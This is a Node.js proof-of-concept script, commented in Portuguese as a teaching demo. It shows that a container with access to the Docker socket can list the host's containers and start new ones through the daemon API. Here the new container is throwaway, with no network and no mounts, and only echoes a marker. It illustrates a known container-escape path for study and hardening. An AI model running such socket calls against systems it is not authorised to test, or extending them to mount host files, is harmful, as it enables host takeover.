// PoC didatica. O container acessa a API do daemon pelo socket.
// A demonstracao nao monta nem le arquivos do host.
const http = require('node:http');

function dockerRequest(method, path, body) {
  return new Promise((resolve, reject) => {
    const request = http.request({
      socketPath: '/var/run/docker.sock',
      method,
      path,
      headers: body ? { 'content-type': 'application/json' } : {},
    }, (response) => {
      const chunks = [];
      response.on('data', (chunk) => chunks.push(chunk));
      response.on('end', () => {
        const text = Buffer.concat(chunks).toString();
        if (response.statusCode < 200 || response.statusCode >= 300) {
          reject(new Error(`Docker API ${response.statusCode}: ${text}`));
          return;
        }
        resolve(text);
      });
    });
    request.on('error', reject);
    if (body) request.write(JSON.stringify(body));
    request.end();
  });
}

async function main() {
  console.log('[*] Script em execucao dentro do container vulneravel');
  console.log(`    uid=${process.getuid()} gid=${process.getgid()}`);
  console.log('[*] Consultando containers atraves do Docker socket');
  const containers = JSON.parse(await dockerRequest('GET', '/containers/json'));
  for (const container of containers) {
    console.log(`    ${(container.Names || []).join(',')} ${container.Status}`);
  }

  console.log('[*] Criando container descartavel, sem rede e sem mounts');
  const created = JSON.parse(await dockerRequest('POST', '/containers/create', {
    Image: 'alpine:3.20',
    Cmd: ['echo', 'DOCKER_SOCKET_POC_OK'],
    HostConfig: { NetworkMode: 'none' },
  }));

  try {
    await dockerRequest('POST', `/containers/${created.Id}/start`);
    const result = JSON.parse(await dockerRequest('POST', `/containers/${created.Id}/wait`));
    if (result.StatusCode !== 0) throw new Error(`Container encerrou com status ${result.StatusCode}`);
    console.log('[+] O daemon iniciou o container descartavel e o comando terminou com status 0');
  } finally {
    await dockerRequest('DELETE', `/containers/${created.Id}?force=1`);
  }
}

main().catch((error) => {
  console.error(`[!] PoC falhou: ${error.message}`);
  process.exitCode = 1;
});
